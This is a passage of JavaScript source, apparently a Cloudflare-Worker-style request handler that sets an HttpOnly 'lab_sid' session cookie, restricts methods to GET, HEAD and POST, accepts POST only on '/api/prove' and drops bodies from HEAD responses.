      headers['Set-Cookie'] = 'lab_sid=' + sid + '; Path=/; HttpOnly; SameSite=Lax';
    }
    return htmlResponse(out.body, 200, headers);
  }

  return notFound();
}

export default {
  async fetch(request, env, ctx) {
    const method = request.method;
    if (method !== 'GET' && method !== 'HEAD' && method !== 'POST') {
      return new Response('Method Not Allowed', {
        status: 405,
        headers: { Allow: 'GET, HEAD, POST', 'Cache-Control': 'no-store' },
      });
    }
    const url = new URL(request.url);
    let res;
    if (method === 'POST' && url.pathname !== '/api/prove') {
      res = new Response('Method Not Allowed', {
        status: 405,
        headers: { Allow: 'GET, HEAD', 'Cache-Control': 'no-store' },
      });
    } else {
      res = await route(request, env, url);
    }
    if (method === 'HEAD') {
      res = new Response(null, { status: res.status, statusText: res.statusText, headers: res.headers });
    }
    return res;
  },
};
